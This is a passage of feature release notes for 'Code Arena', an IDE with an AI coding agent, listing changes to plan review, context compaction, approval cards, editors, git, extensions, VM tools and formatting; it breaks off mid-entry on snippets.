- **Plan review in plan mode.** A proposed plan shows what a second reading said, then Approve,
  Approve, asking before each change, Another Way... and Reject... (each asks why), and Change step
  N on each step; the review is said to the agent as the next turn.
- **Undo a step, carry on an earlier plan.** 'Undo step N' puts a begun step's files back (after a
  confirmation, with a toast); with no plan, the view offers to carry on the plan an earlier session
  of the folder left unfinished.
- **Plan bar.** The plan's bar over the input shows a progress bar and 'waiting for your review',
  and opens to the steps with a click.
- **Compare editor.** Compare Active File with Saved (Ctrl+K D) or with Clipboard (Ctrl+K C), or pick
  two files with Select for Compare and Compare with Selected (from the tab or Explorer menu). The
  compare opens side by side as in VS Code: matching lines line up, hatched rows fill the gaps,
  changed words are marked, and both sides scroll together. When the editor is narrow it switches to
  the inline view. The file's own side can be edited and saved with Ctrl+S, and the arrow by each
  change reverts it. The toolbar shows the lines added and removed, and has Previous/Next Change
  (Shift+Alt+F5, Alt+F5), the inline toggle, Show Whitespace Differences, Swap Sides and Open File.
- **Agent changes open in the compare editor.** Opening a change from the Changes view shows the file
  before the agent beside the file itself, with Revert and Accept in the toolbar.
- **Context ring.** A ring with the share used sits before Send in the chat's box, amber near the
  compaction threshold and red at it. Click it to see what fills the window: a bar by kind with the
  threshold, each kind with the room kept for the answer and what is free, the biggest messages, who
  set the threshold, What fills it, and Compact now.
- **Context view.** The Context tab lists what fills the next request part by part. Each part opens
  to its pieces: each tool's definition, each message. It also says how the tokens were counted and
  what could be freed, with Compact now. Agent: Show the Context and Agent: Compact Now are in the
  palette.
- **Compaction settings.** The status bar's Context item (USED / LIMIT, amber at the threshold)
  opens the settings. Compact at a share of the window (20-95%, default 80), only when a request
  would not fit, or as your Arena account says. Keep the recent part within 5% to ten points under
  the threshold (default 25). The settings are checked, have Defaults, apply live and are kept in
  settings.json (also: Agent: Compaction Settings...).
- **Corner bubbles while you look elsewhere.** When the window is not in front or the Agent view is
  hidden, Code Arena tells you in the bottom-right corner (up to four bubbles). 'Waiting for you:
  TOOL' can be answered there with Allow, Always or Deny. 'Ready: the agent finished' has a Reply
  box and Send. 'The turn failed' shows the error. Ready and failed bubbles close after 20 s, and a
  click on a title opens the Agent view. A call answered anywhere is not asked again.
- **Desktop Notifications.** A new checked entry in the Manage menu (setting
  `codeArena.desktopNotifications`, off by default). While the window is minimized, notifications go
  to the desktop through notify-send, osascript or PowerShell. The window asks for attention when a
  bubble comes while it is not in front.
- **Add to chat from the editor.** Code Arena: Add to chat (Ctrl+L, or the editor's right-click
  menu) puts the selection, or the caret's line, in a chip over the chat's box ('src/cart.rs:12-30',
  '(unsaved)' when the file has changes not saved). X leaves it out, and adding the same lines again
  replaces their chip; the box keeps 8 at most. A dashed '+ path:line' chip offers the editor's
  current lines. Lines sent with no words go as 'Look at these lines.', and they come back to the
  box if the message is refused.
- **Explain this, Fix this, Complete this.** From the editor's right-click menu, each asks about the
  selected lines at once (queued while an answer is written) and leaves the chips in the box alone.
- **The model reads the lines it is sent.** Each piece goes with three lines around it, numbered as
  read_file numbers them; an unsaved piece goes as the person sees it. The pieces appear under the
  question as 'Sent with it' and are kept with it.
- **Add to Chat in the Explorer.** A row's menu puts its @path before what is typed in the chat's
  box.
- **Reply quoting part of an answer.** Select words in a finished answer and a toolbar offers Reply,
  Ask about this and Copy. Reply puts the words over the box as 'Quoted in your reply' (cut to 4,000
  characters; X or Backspace in an empty box takes it away; it comes back if the message is
  refused), and the model reads the quote before your words. Ask about this sends a question about
  the words at once ('Explain this', 'Say more', 'Give an example', or your own), leaving the box as
  it was. Chat: Reply Quoting the Selection is Ctrl+Shift+'.
- **Pictures, sounds and videos a tool made show under its card.** When a tool saves a file under
  `.code-arena/media/`, its card shows a small copy of each picture, and a card for each sound or
  video that opens it in the system's player. While a tool that draws or films runs, its card says
  'Drawing the picture…' or 'Making the video, a few minutes…'.
- **A picture viewer over the whole window.** Click a tool's picture to see it fitted to the window.
  Zoom with + / − / 0, Ctrl+wheel or the bar's buttons, go through the call's other pictures with
  the arrows or the arrow keys, open it in the system's viewer, or Save As to a path in the project.
  Escape closes the viewer.
- **Attach files to a message.** The chat's paperclip (the system's file dialog), a file dropped on
  the box, or files copied in a file manager and pasted with Ctrl+V go up to Arena at once. Each is
  a chip over the box: a picture as itself, another file by its name with 'Uploading N%' and a bar,
  then its size (', cut to fit'), or what went wrong ('Larger than 20 MB.'). Its X takes it away.
- **The model reads what is attached.** A document's text goes after your words between `<uploaded>`
  markers, and a picture goes as an image part to a model that sees. Otherwise the box says 'MODEL
  cannot see images: it gets their names only.' The message waits for every upload, files alone are
  sent as 'Look at these files.', at most ten go with one message, and there is no paperclip without
  Arena.
- **A question shows its files.** Under the bubble: pictures as small pictures, other files as chips
  with their size, kept with the session.
- **Diagrams in answers.** A ```mermaid (or ```mmd) block in an answer is drawn as a diagram where
  it is written, in the window's theme, once its fence is closed. It is drawn by mermaid-cli (the
  project's own or on PATH) or else by a headless Chrome/Chromium with a local mermaid.js. Show Code
  and Show Diagram switch between the drawing and its source, and Open in Browser opens a page that
  draws it. A diagram that does not parse shows Mermaid's error over its code. Where nothing can
  draw diagrams, the block says what to install and Open in Browser still shows it.
- **The approval card says what you are allowing.** Before a call runs, the card's title says what
  it does ('Run this command?', 'Allow edit_file to change this file?'). It says when a command has
  no time limit or runs in the background, and the sentence under the buttons says what 'Always for
  this session' spares you. A call that asks every time (stopping a command, a hook's ask) offers no
  Always.
- **Laya reads commands before they run.** When you are signed in to an Arena that has Laya, the
  card shows Laya's line ('Laya: destructive 96%, outside the workspace 93%, network 3%'). A command
  at 60% or more asks even in yolo mode and past an allow rule, and a -p run refuses it. If the
  Arena has no Laya, or gives no answer within 3 seconds, commands are asked about exactly as
  before.
- **Markdown preview.** Markdown: Open Preview (Ctrl+Shift+V), Open Preview to the Side (Ctrl+K V)
  and Show Source, also from the breadcrumb's Preview button: a 'Preview' tab draws the file with
  the chat's Markdown renderer (tables too), follows its text 150 ms after typing, draws the
  project's pictures, opens linked files (a linked Markdown file in the preview's group), scrolls
  to #headings by GitHub's names and opens web links in the browser.
- **Tasks view.** A Tasks view sits beside the Agent and lists the session's sub-agents, those at
  work first, then those that ended. Each row shows its status, its title, a pencil when it may
  change files, 'as ASSISTANT · now · 12 s · 3.4k tokens · 5 tool calls' and Stop. The header says
  'N at work' and has a help button.
- **A sub-agent's detail.** Open a sub-agent to see what it was asked, its tools, each step's
  thinking, words and calls, what it is doing now, its report and its errors. Stop it while it
  works, or go Back to the list.
- **Sub-agent lines in the thread.** A task call is now one line: its status, its description,
  'Working…' or its report's first line, its time, tokens and model. Clicking it opens the sub-agent
  in Tasks. Calls in a row are grouped as '3 sub-agents · 2 working'.
- **Quick diff in the gutter.** While you type, bars beside the line numbers show the lines changed
  since git's index: green for added, blue for modified and a red triangle where lines were deleted.
  The same marks show on the overview ruler. They are read again after a save, a stage or a commit.
  `scm.diffDecorations` (all/gutter/overview/none) picks where they are drawn. Alt+F3 / Shift+Alt+F3
  (and Alt+F5 / Shift+Alt+F5 outside a compare) go to the next or previous change.
- **Problems view.** See every source's problems (project check, tasks, language servers, security
  review, code review), each in its own section with per-file folds. Rows show the severity icon,
  message, source(code) and [Ln, Col]; a click opens the file at that place. Filter by text, **/*.ts
  or !exclude, and show or hide errors, warnings, infos or everything outside the active file. The
  view counts what the filter hides and has Clear Filters and Collapse All. A row's menu has Copy,
  Copy Message, Fix with Code Arena and Quick Fix....
- **Problems in the editor.** Problems show as squiggles in open files and in files opened later,
  with the message as the hover and a mark in the overview ruler. A light bulb on each marked line
  (or Ctrl+.) offers Fix with Code Arena for that line or for the whole file.
- **Problem counts.** The status bar shows real error, warning and info counts instead of 0, and a
  click shows Problems. The Problems icon in the activity bar has a badge with the total.
- **Fix this sends the problems.** The editor's 'Fix this' now sends the problems marked in the
  selected lines along with them.
- **Extensions from a .vsix.** You can install a VS Code extension from a .vsix file. Code Arena
  reads it without running any of its code and keeps only the files its themes, icon themes,
  snippets, languages, grammars, keybindings and configuration defaults name. A package with a name
  that leads out of it, or with a link in it, is refused whole. A new version replaces the old one
  and keeps it on or off as it was.
- **Import from VS Code.** You can see the extensions that VS Code, VSCodium and Insiders installed
  on this computer, the newest copy of each, and import one. VS Code's own copy is left untouched.
- **Recommended extensions.** The project's `.vscode/extensions.json` is read, and each
  recommendation is marked Installed, Built in, Not supported (with what to use instead), On this
  computer, or Not here. You can also uninstall an extension, or turn it off so its contributions
  stop applying.
- **Banners under the title bar.** The window now says when its session has stopped (the editor and
  unsaved text stay), when the agent has no model, and shows Arena's broadcasts (info, warning,
  critical; newest first). X dismisses one; critical ones stay.
- **The IDE opens without signing in.** The editor, terminal, git and tasks work with no model;
  a message to the agent gets a notice saying how to sign in instead of a failed turn.
- **Arena's settings applied live.** When Arena's models or skills change, the window's model
  picker and the / menu pick them up within about 30 seconds, without a reload.
- **A skeleton while the session starts.** The window shows its shape until the first state
  arrives, instead of an empty workbench.
- **Code Studio connect.** `code-arena ide --connect` (signed in with `code-arena login`) dials
  Arena's Code Studio over a WebSocket with your API key, as "FOLDER on MACHINE" with its git
  project and branch. A lost or silent link is dialled again after 1 s, doubling up to 30 s, and the
  folder keeps its id between runs. The run's own key never leaves the machine. A refusal or a
  deletion in Code Studio ends it.
- **Ports view.** The panel's Ports view says the folder is on this machine, so what its programs
  listen on is already at localhost.
- **Help overlay.** Help: Show Help, or Help > Code Arena Help, opens a sheet at the window's right.
  It says what Code Arena is for and what each of its 23 parts does, gives 21 step-by-step recipes
  and lists the keys as the keymap has them now, with a link to the manual when the session gives
  one. The '?' in a view's title, or Help: the Chat in the chat's More menu, opens it with that part
  first. Escape, the cross or a click beside it closes it.
- **About dialog.** Help: About and the activity bar's info button show the version, licence,
  folder, log and source, with Copy, View Licence and Open Source. Help: View License and Help:
  Documentation are in the Help menu too.
- **Manage menu.** The gear now has Settings, Extensions and Keyboard Shortcuts beside the Command
  Palette and the colour theme, each with its keys.
- **VS Code's keymap.** Keys resolve as in VS Code: the last rule whose `when` holds wins. `when`
  has `!`, `&&`, `||`, brackets, `==`, `!=`, `<`, `<=`, `>`, `>=`, `=~ /re/` and `in` / `not in`. It
  reads live context keys such as `editorTextFocus`, `terminalFocus`, `sideBarVisible`,
  `activeViewlet`, `resourceLangId` and `config.*`. VS Code's default table fills the keys no
  command takes.
- **keybindings.json.** Your own rules from keybindings.json apply at once when you save the file or
  it changes on disk. They can use `[KeyA]`, `oem_1`, `mac`/`linux`/`win`, and `-command` takes a
  default away. A rule that cannot be read is skipped and named in a notification.
- **Chords as in VS Code.** The status bar says '(Ctrl+K) was pressed. Waiting for the second key of
  the chord…'. A second key that ends no chord is 'not a command' for 4 s and no longer runs on its
  own. A chord now completes in the editor even when its second key is Ctrl+S, Ctrl+W or Enter.
- **Terminal keys.** The terminal leaves to the workbench only the keys of the commands it skips the
  shell for, plus chords. `terminal.integrated.commandsToSkipShell` adds or removes (`-id`)
  commands, and `allowChords` and `sendKeybindingsToShell` work as in VS Code.
- **Keys shown are the ones in force.** The palette, the menus and the tab menu show your own key
  for a command when you set one. On macOS, Ctrl in a default key is Cmd and keys show as macOS
  writes them (⇧⌘P).
- **Save All, Save without Formatting and Revert File.** Ctrl+K S saves every tab with unsaved
  changes, Ctrl+K Ctrl+Shift+S saves without the on-save fixes, and File > Revert File reloads the
  file from disk.
- **A save never silently overwrites someone else's change.** If the file changed on disk after it
  was read, saving asks VS Code's question: Overwrite, or Compare your version with the file on
  disk.
- **Hot exit.** Unsaved text is backed up a second after you stop typing. At the next start it comes
  back into its tab, still unsaved, as one edit over the disk text. Saving or discarding drops the
  backup (files.hotExit).
- **Auto save.** files.autoSave supports afterDelay (files.autoSaveDelay), onFocusChange and
  onWindowChange. It pauses for a file that changed on disk and says so once.
- **Fixes on save.** files.trimTrailingWhitespace, files.insertFinalNewline and
  files.trimFinalNewlines run on Save. Each can be undone by itself and line endings are kept.
- **Open files catch up at once.** When the window regains focus, or after the agent's
  edit_file/write_file, the open files are checked on disk straight away instead of at the next
  watch tick.
- **Exit with unsaved text.** File > Exit and the title bar's close button back up unsaved text
  first. With hot exit off they ask Save / Don't Save.
- **Indentation per file.** Each file's indentation comes from `editor.tabSize`,
  `editor.insertSpaces` and `editor.detectIndentation` (detected from its first 10,000 lines). Tab,
  Enter, Indent and Outdent use it, and a tab is drawn that wide. The status bar's 'Spaces: 4' /
  'Tab Size: 4' opens Indent Using Spaces/Tabs, Change Tab Display Size, Detect Indentation from
  Content and Convert Indentation to Spaces/Tabs. A pick stays until those settings change.
- **Line endings in the status bar.** 'LF' / 'CRLF' shows the ending most of a file's lines have, or
  `files.eol` for a new file (auto = the system's). A click picks another, and the file is saved
  with every line ending that way. The UTF-8 item says only UTF-8 is read and written.
- **Language mode detection.** A file's language is found as in VS Code: by `files.associations` (a
  pattern with a `/` against the path, else against the name), then the file's name, then its
  extension, then its first line (`#!/usr/bin/env python3`, `<?php`). Settings in a `[lang]` block
  apply to it, and the status bar names it as VS Code does (TypeScript, Shell Script, JSON with
  Comments).
- **Change Language Mode.** Click the status bar's language or press Ctrl+K M to pick another
  language for the file, or Auto Detect. The file is coloured again at once, and the choice lasts
  until its tab closes. "Configure '<lang>' language based settings..." adds an empty `[lang]` block
  to your settings.json and opens it.
- **Commands with no time limit above the chat's box.** See every job the agent started with no
  time limit or in the background under '2 commands, 1 running' (a click folds them all): each with
  a spinner or a dot, 'job N', its command, 'running, no time limit', 'running in the background' or
  'exit code 0 after 3m 12s', and 'Stop job N'. Open one to follow the last 200 lines of its output;
  the newest one running opens by itself. The bar takes a quarter of the window at most.
- **The agent carries on when a long command ends.** When a job with no time limit ends while
  nothing runs, the thread says 'Job N ended with exit code 0.' and the model carries on from its
  output in a turn of its own, as in the terminal. A job you stopped only gets the notice.
- **Right-to-left and mixed text in the chat.** Persian, Arabic and Hebrew stand on the right: the
  box and the request bubbles lay out each line by its own words, an answer's paragraphs, headings
  and quotes follow their first strong letters (a quote's bar moves to the right), a list puts its
  bullets on the side of its first item, and code blocks stay left to right. Thinking, queued
  requests and quotes do the same, and plan step and session titles are isolated so they do not
  reorder the words around them.
- **Memory view.** See what the agent remembers, grouped as This project, About you and The
  company's, pinned ones first with their kind. Find a memory by its words, keep one with Remember
  something… (up to 500 characters, for this project only or every project), forget your own, open
  the project's long memory, and see when memories are kept on this machine. The view is gone when
  Arena denies memory.
- **Goal mode in the IDE.** Chat: Work Toward a Goal… (the target in the chat's header, or `/goal
  TEXT`) opens a form for the goal, how it is checked (a command succeeds, a condition holds, or the
  agent writes it down first) and its budget (until it is met, or steps, minutes and tokens). The
  agent then works on it turn after turn until the check passes, the budget is spent or it gets
  stuck.
- **The goal's bar over the chat box.** It shows the goal's status, what it has spent (`turn N · X
  of Y steps · …`) with a budget bar that turns to the warning colour at 90%, the check and how the
  goal ended. Pause, Resume, Cancel and Put away are on the bar, with the goals waiting after it
  (each with a drop) and Start the next. Add a Goal After This One…, Pause, Resume and Cancel the
  Goal are in the palette too.
- **Loops in the IDE.** Chat: Loops… (or `/loop`) lists the loops, each with how often it runs,
  whether it may change files, its runs, the runs it skipped and how its last run went, and a stop.
  It also adds a loop: a prompt run every 15 minutes, 30 minutes, 1 hour, 4 hours or 1 day. A bar
  over the box says how many loops run, and each run's report goes to the agent with your next
  message.
- **Skills view.** Every skill the agent reads, under This project, Yours, From Arena and Built in,
  each group folding and saying its folders. A click opens the project's or your skill's SKILL.md
  (others go into the chat's box as /name); Export (.zip) and Use in the Chat on hover. New Skill
  makes one for this project, in Arena or on this computer, and opens it. Refresh and Collapse All
  are in the title. Its More menu has Import Skills..., which previews what comes in, where it
  goes, and Replace, Rename or Skip for a name already there, with secrets left out. It also has
  Export the Project's and Yours..., Export All... and the Built-in Skills on/off.
- **Workspace trust.** The first time you open a folder, Code Arena asks whether you trust its
  authors, since it runs some of the folder's own programs (formatters, language servers, tasks,
  debuggers, notebook kernels, project tools). You can trust the parent folder too. Until you trust
  it, the folder is in Restricted Mode: a banner and a "Restricted Mode" status bar item say so.
  **Workspaces: Manage Workspace Trust** asks again or takes the trust back. The answer is kept on
  this computer, and a feature refused for an untrusted folder shows a toast with Trust.
- **Merge conflicts in the editor.** A file with <<<<<<< / ||||||| / ======= / >>>>>>> markers shows
  the current change in green, the incoming change in blue and the common ancestor in grey. Each
  marker line says which side it is, with marks in the overview ruler. Click Accept Current Change,
  Accept Incoming Change or Accept Both Changes after the conflict's first line, or use the Merge
  Conflict commands (Accept Current, Incoming or Both, Accept All Current, Incoming or Both, Next
  and Previous Conflict). Each accept is undone with one Ctrl+Z. merge-conflict.decorators.enabled
  and merge-conflict.codeLens.enabled turn the colours and the lens off.
- **Automation view.** The Automation view lists this machine's schedules: each shows its name
  (struck through while off), how often, its mode and next run, its prompt and its last run. Run it
  now, Turn off/on and Remove show while the pointer is on a row. New Schedule asks for a name,
  every 30 minutes to 7 days, a time of day for daily ones, the mode, the folder and what to do. Due
  schedules run while the IDE is open, and with it closed after `code-arena schedule install`.
- **Arena's agents and scheduled tasks in the IDE.** Agents in Arena runs an Agent Studio agent with
  what it is given, and its run is followed here step by step until it ends. Scheduled tasks in
  Arena shows each task's cron, last run and next run, and runs one now in Arena.
- **Schedules can be turned off.** A schedule that is off is kept but not run when due, and
  `code-arena schedule list` says so.
- **Extensions view.** Ctrl+Shift+X lists your installed extensions. Each row shows the icon, name,
  version, description and publisher, what the extension brings, a warning for what is not used
  here, a switch to turn it on or off, and Uninstall (asked first). The view also lists the
  project's recommendations from .vscode/extensions.json, and the extensions that VS Code, VSCodium
  or VS Code - Insiders have on this computer, with Import or Update.
- **Install from VSIX and extension search.** 'Extensions: Install from VSIX...' (palette, or the
  view's ... menu) asks for the path of a .vsix. The search box finds extensions by name, id,
  publisher or description, and @installed, @enabled, @disabled, @recommended and @local narrow it.
  The title also has Refresh and Clear Extensions Search Results, and the palette has Show Installed
  and Show Recommended Extensions.
- **Rate an answer.** Under an answer of a chat kept in Arena you can give a thumb up or down. A
  down vote can carry a reason (Wrong, Incomplete, Too long, Unsafe, Ignored instructions, Other).
  Either vote can carry some words and 'Share this chat with the admins'. Take back removes the
  rating, and the thumb you gave is still shown after a reload.
- **Virtual machines for the agent.** The agent can list your VirtualBox, VMware, libvirt and
  Hyper-V machines, start and stop them, take and restore snapshots, save the screen, run commands
  in the guest, copy files in and out, and run a whole test in one go with vm_test (restore a
  snapshot, copy in, run, bring back logs and the screen into .code-arena/vm, then restore the
  snapshot). The tools appear only when a hypervisor is installed.
- **Sign in to a VM.** When a VM tool needs the guest's user and password, a 'Sign in to VM' dialog
  asks for them. It says so when the guest refused the last sign-in, offers 'Keep it in the keyring'
  when a keyring is available, and closes when another window answers. A corner bubble tells you it
  is waiting. The password never shows in the chat, and it is saved to the keyring only after the
  guest accepts it.
- **Zoom the window.** View: Zoom In (Ctrl+=, Ctrl+Shift+=, Ctrl+Numpad+), Zoom Out (Ctrl+-,
  Ctrl+Numpad-) and Reset Zoom (Ctrl+Numpad0) make the whole native window 20% larger or smaller a
  step, from -5 to 9, kept as window.zoomLevel. Two quick presses are two steps.
- **Accessibility options over any theme.** More contrast gives secondary text the text's colour and
  makes borders stand out. Strong focus rings mark the keyboard's place in the text's colour.
  Reduce motion stops the spinners. Colour-blind safe colours use blue and orange for added and
  removed, passed and failed. The text size makes the workbench larger and leaves the editor's text
  as it was.
- **Accessibility toggles.** Toggle High Contrast Theme, Toggle More Contrast, Toggle Colour-Blind
  Safe Colours and Toggle Reduce Motion are in the Command Palette.
- **Status bar agent and window items.** The status bar shows the agent's mode (red in Yolo) and
  model; click either to change it in a quick pick (Chat: Open Mode Picker / Open Model Picker). It
  also shows a spinner with the count of commands running with no time limit, the last turn's time
  and tokens ('12 s · 8.6K in (73% cached) · 1.2K out'), a dot for the session's connection, and
  'code-arena <version>', which opens About. The Local remote item offers Open Folder and Open
  Recent. Every item has a tooltip.
- **Compact the chat and see where it was compacted.** Type /compact and press Enter, or run Compact
  Now, to have the model summarize the older part of the chat. It is refused while an answer is
  being written and when there is too little to compact. A line over the box says it is
  compacting, and a toast says how it ended. A 'Chat compacted' divider then sits after the last
  turn it covers: Show summary shows what the model goes on with, and after another compaction
  the divider moves and shows the latest summary. Questions the summary covers can no longer be
  edited or answered again.
- **Checklists in the Plan view.** The checklist on in the session shows 'N/M done' and Turn off,
  and its items are boxes you tick, each with how the model did or checked it. With none on, you
  turn one of yours or the repository's on, and make, edit or delete your own (its items one per
  line).
- **The chat's own commands work in the IDE.** /help, /model, /mode, /thinking, /cost, /mcp,
  /commands, /skills, /plan, /checklist, /commit, /hooks, /memory, /remember, /project, /assistant,
  /arena-agents, /arena-tasks, /sync, /tools, /permissions, /compact-at, /sandbox, /jobs, /search,
  /output-style and /web answer in the thread. /compact, /rewind N, /fork [N] and /resume ID do what
  the window's own buttons do. /tasks, /context, /projects, /loop, /goal TEXT and /resume open their
  views, and /review asks the model to review the changes not committed yet. The / menu lists these
  commands first.
- **!command in the chat.** Type !git status to run a command yourself: its output shows in the
  thread and the model reads it with your next message. Sent while the agent works, it runs when the
  turn ends.
- **After each turn, as in the terminal.** git.autoCommit commits what the turn changed, your
  statusLine command's line shows in the status bar, what background work said shows as toasts, and
  after a long turn the agent is reminded to keep what it worked out.
- **Chats in Arena under the sessions.** The Sessions view lists your Arena chats ("ALI'S CHATS"),
  newest first, with a Find a chat box that matches title or folder words. It shows at most 200,
  then "N more: find one by its title." Chats already kept with a session of this folder are left
  out. Code Arena's own chats have the terminal icon. A click continues the chat here, in its
  session or in a new one filled with its history, with a spinner on the row while it opens.
- **Send the other sessions to Arena.** The section's title has Send the Other Sessions Here: each
  session of the folder that Arena lacks goes to its chat, and a toast says what it came to.
- **Sync mark in the chat header.** The chat header says where the session stands with its Arena
  chat: In step, N to send, Web news or Not in step, with the full words on hover. A click shows the
  sessions.
- **Web news taken in while idle.** Between turns, what the web chat adds comes in at once, and the
  thread and the list are drawn again. The session's notices (Arena out of reach and back, messages
  taken in) show once, as toasts. After each turn the chat in Arena is let go in the background, and
  closing the window sends what Arena still lacks.
- **Tools picker.** The wrench in the chat box's toolbar shows how many tool groups are on. Click it
  for 'Tools: N of M on': Code Arena's own tools (always on), the Arena project's tools and each MCP
  server's. Each group has an icon, a shield when it asks you before each call, an About that shows
  what it is for and its functions, and a switch. Turning a group off keeps it off for the session,
  including tools that join later. A change made while an answer runs applies when the answer is
  done. Customize tools… is at the foot of the list. The wrench is hidden when the model calls no
  tools.
- **MCP servers in the status bar.** The plug shows connected/total servers, in the warning colours
  when one is down. Click it, or run MCP: List Servers, for the MCP servers dialog. It lists each
  server's state, its tools or why it is not connected, its address (without user, password or
  query), when it is tried again, and Try again (also Try All Again). A footer says which settings
  turn Arena's tools and Farzan Graph's on and off.
- **Other providers dialog.** The plug beside the chat's pickers, or More → Other Providers…, lists
  the providers of your own keys: each one's API (Messages API or Chat completions), its address,
  where its key comes from (kept here, from its variable, or no key in red), up to four of its
  models, and a button to remove it. You can add Anthropic, OpenAI, DeepSeek, OpenRouter, Mistral or
  another API (its name, address and what it speaks). The key goes in a password field and is
  checked by listing its models. It is kept in credentials.json, which only you can read, and is
  never shown again. The models appear at once in the model picker as provider:model. When Arena's
  admins do not allow other providers, the dialog says so.
- **Work as an Arena assistant from the chat.** The chat's More menu has an Assistant submenu (None:
  Code Arena's own, then yours and those shared with you, each with its description and model, a
  check by the one at work; dimmed while a turn runs), and Chat: Work as an Assistant… is a quick
  pick. /assistant [N|NAME|none] works in the chat's box too; what it says comes as a bubble.
- **Put the session in an Arena project.** The More menu's Project submenu and Chat: Put the Session
  in a Project… offer In no project and the projects you add to, with "its repository's" by the one
  this folder's repository is in; /project NAME|N|none and /project new NAME work in the chat. The
  status bar shows the project the session counts to, and a click changes it.
- **Projects view.** Mine, Global and All I See, a box to find a project, New Project (global when
  you may) and Refresh; each row says global, archived, your role, how much of its goals are done,
  this month's spend of its budget, whether this session counts to it and whether this folder's
  repository is in it, and the pointer on a row puts the session in it.
- **Accounts menu.** The Accounts button in the activity bar opens a menu that says whose key is in
  use and on which Arena. From it you can open Your Account in Arena, open People (Admin) if you may
  manage people, sign in as someone else, send feedback, or sign out (you are asked first). The
  button has a warning dot while you are signed out or Arena refused the key.
- **Sign in from the window.** Sign In with User Name and Password... asks for the Arena's address,
  your user name, your password and then your authenticator code if the account has one. The session
  then picks up the new key in the same window without restarting.
- **Send Feedback.** Send Feedback... is in the Accounts menu, the Manage menu and the palette. You
  say whether it is an idea, a problem, praise or something else, and Arena's admins get it and may
  answer you there.
- **Open Folder.** File: Open Folder... (Ctrl+K Ctrl+O), the welcome's button or the Explorer's
  "..." menu lists a folder as VS Code's simple dialog does: Open <folder>, "..", its folders (Enter
  goes in), the folders opened before, and "Go to <path>" for a whole path typed (/, ~/, C:\). The
  window then works on that folder in a new session (the last one stays in Sessions). Its tabs, tree
  and terminals are made again, and the folder's own layout comes back. Changes not saved are asked
  about first.
- **Open Recent.** Ctrl+R lists the folders opened before (ten, then More...). Clear Recently
  Opened... forgets them.
- **Welcome.** An empty window says "No file is open" and offers Open Folder... above its keys. An
  empty second group says "Drag a tab here, or open a file."
- **Changed files as a tree or a list.** Source Control and Agent changes can show changed files as
  a tree or as a list. Use View as Tree / View as List in the view's title; in a tree, Collapse All
  folds every folder. `scm.defaultViewMode` sets the starting view, and the choice and the folded
  folders are kept for the folder. With `scm.compactFolders`, a folder that holds only one folder
  shares its row with it (`tests/unit`).
- **Folder actions on changed files.** In a tree, a folder row has its group's actions for every
  file under it: Stage, Unstage and Discard in Source Control, and Accept and Revert in Agent
  changes. Revert asks once for the whole folder.
- **Branches in Source Control.** Checkout to... (from the palette or the status bar's branch item)
  lists your branches, remote branches and tags, and can create a new branch or create one from
  another ref. Create, Rename and Delete Branch check the name as you type. Deleting a branch that
  is not merged asks 'Delete anyway?'. Undo Last Commit stages its changes again and puts its
  message back in the box.
- **Pull, Push, Fetch and Sync.** The view's … menu has Pull, Pull (Rebase), Push, Push (Force with
  Lease), Publish Branch, Fetch, Fetch From All Remotes, Sync, Commit & Push and Commit & Sync. Sync
  asks first while git.confirmSync is on ('OK, Don't Ask Again' turns it off) and rebases while
  git.rebaseWhenSync is on. A branch with no upstream is published. Git's errors appear as toasts in
  git's own words, and a fetch, pull, push or sync is stopped after 10 minutes.
- **Sync in the status bar.** The status bar shows the branch (with '*' while there are changes) and
  '0↓ 1↑'. Clicking it syncs, its icon turning while git works; a branch with no upstream shows a
  Publish cloud. When nothing is left to commit, a 'Sync Changes 1↓ 2↑' or 'Publish Branch' button
  appears under Commit. With git.autofetch on, the remotes are fetched every three minutes.
- **Keyboard Shortcuts editor.** Preferences: Open Keyboard Shortcuts (Ctrl+K Ctrl+S) lists every
  command with its keys, its when and its source. Search by words, by keys in quotes, by @source: or
  @command:, or press Record Keys and the keys themselves.
- **Change a shortcut where it is listed.** Double-click a row or press Enter, then press one key or
  a chord of two and Enter. The other commands on those keys are named. The row's menu adds, removes
  or resets keys, changes the when (checked before it is written) and copies the rule or the
  command's id.
- **keybindings.json written as VS Code writes it.** A default is taken away with -command and the
  new rule is added after it, and the person's own rules are changed in place. The other rules and
  comments are kept. Rules that do nothing are listed above the table, and Preferences: Open
  Keyboard Shortcuts (JSON) opens the file.
- **3-way merge editor.** Open a file in conflict with **Resolve in Merge Editor** (the conflict
  lens, the palette, or the merge icon on a Merge Changes row in Source Control; a row click opens
  it too when `git.mergeEditor` is on). The incoming and current sides each show their branch and
  commit. Take a conflict from either side with **Accept Incoming**, **Accept Current** or **Accept
  Combination**, or with the check in a side's margin. You can also edit the result, which is the
  file itself, and save it with Ctrl+S. The header says how many conflicts remain, steps through
  them with Previous and Next (both sides follow), and **Reset** puts back the text the editor
  opened with. **Complete Merge** saves the file, stages it and closes the editor. It asks first
  while conflicts remain. A file that is not text is refused, and a banner says when git has already
  merged the file. Below 700 px the three panes stack into one column.
- **Formatters found for each file.** The IDE finds the formatters for each file, in order: Prettier
  (from the nearest node_modules, then the PATH), Ruff and Black (from the folder's .venv, then the
  PATH), gofmt, rustfmt (with the edition from Cargo.toml), clang-format and dotnet format. Each one
  says whether it can run, why not, and how to install it.
- **Your own formatters.** Add them to settings.json under "formatters" (command, args, languages or
  extensions, rangeArgs), with ${file}, ${relativeFile}, ${workspaceFolder}, ${tabSize} and range
  placeholders. The text goes in on standard input and comes back on standard output.
- **Formatting runs sandboxed.** Formatters run in a read-only sandbox with their own /tmp and no
  network. They get none of Code Arena's keys, NO_COLOR is set, at most four run at once, and each
  has 10 s (30 s for dotnet format). They run only in a trusted folder, and a fault's line:col is
  reported back.
- **Prettier settings.** prettier.printWidth, tabWidth, useTabs, semi, singleQuote, trailingComma,
  bracketSpacing, arrowParens and endOfLine apply when the folder has no Prettier configuration of
  its own.
- **Inline AI code completion.** Pause typing for 300 ms and the model's suggestion shows as grey
  ghost text at the cursor. Tab takes it; Escape or moving the caret drops it, and typing its next
  letters keeps the rest. It uses the session's model with that model family's fill-in-the-middle
  tokens (Qwen, DeepSeek, CodeLlama, StarCoder) and sends 6000 characters before the cursor and 2000
  after. It is never asked after only blanks, in files over 1 MB, or while the agent works. Answers
  are cached, older requests are dropped, and after a refusal (429) it waits 30 s before asking
  again.
- **Status bar: Complete.** Click `Complete` / `Complete off` to turn code completion on or off
  (`codeArena.inlineCompletion.enabled`, your own setting, with `editor.inlineSuggest.enabled`). The
  item pulses while an answer is on its way, and its tooltip shows the last failure.
- **Snippets.** Snippets from your own `snippets/NAME.json` (one language) and `NAME.code-snippets`
  files, and from the project's `.vscode/NAME.code-snippets`, are suggested as you type their prefix
  ("User Snippet" or "Workspace Snippet"). Their scope, include and exclude globs are followed, and
